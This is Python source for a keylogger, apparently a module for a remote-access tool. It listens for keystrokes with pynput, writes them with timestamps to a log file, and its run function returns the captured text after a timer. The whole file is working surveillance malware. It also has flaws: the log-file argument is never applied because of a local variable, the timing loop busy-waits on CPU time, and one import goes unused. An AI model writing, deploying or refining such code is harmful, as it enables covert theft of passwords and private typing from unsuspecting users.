import time
import os
import sys
from datetime import datetime

from pynput.keyboard import Listener, Key
import pyautogui


FICHIER_LOG = "kindly.txt"

def read_all_file(path):
    with open(path, "r", encoding="utf-8") as file:
        return file.read()

def on_press(key):
    try:
        if key == Key.enter:
            key_data = f"\n"
        else:
            key_data = f"{key.char}"
    except AttributeError:
        key_data = f"{datetime.now().strftime('%Y-%m-%d %H:%M:%S')} - {str(key)}\n"

    with open(FICHIER_LOG, 'a') as log_file:
        log_file.write(key_data)


def run(**args):
    timer = int(args.get("timer", "5"))*60
    FICHIER_LOG = args.get("tempfile", "kindly.txt")
    with Listener(on_press=on_press) as listener:
        while time.thread_time() < timer:
            pass
    return read_all_file(FICHIER_LOG)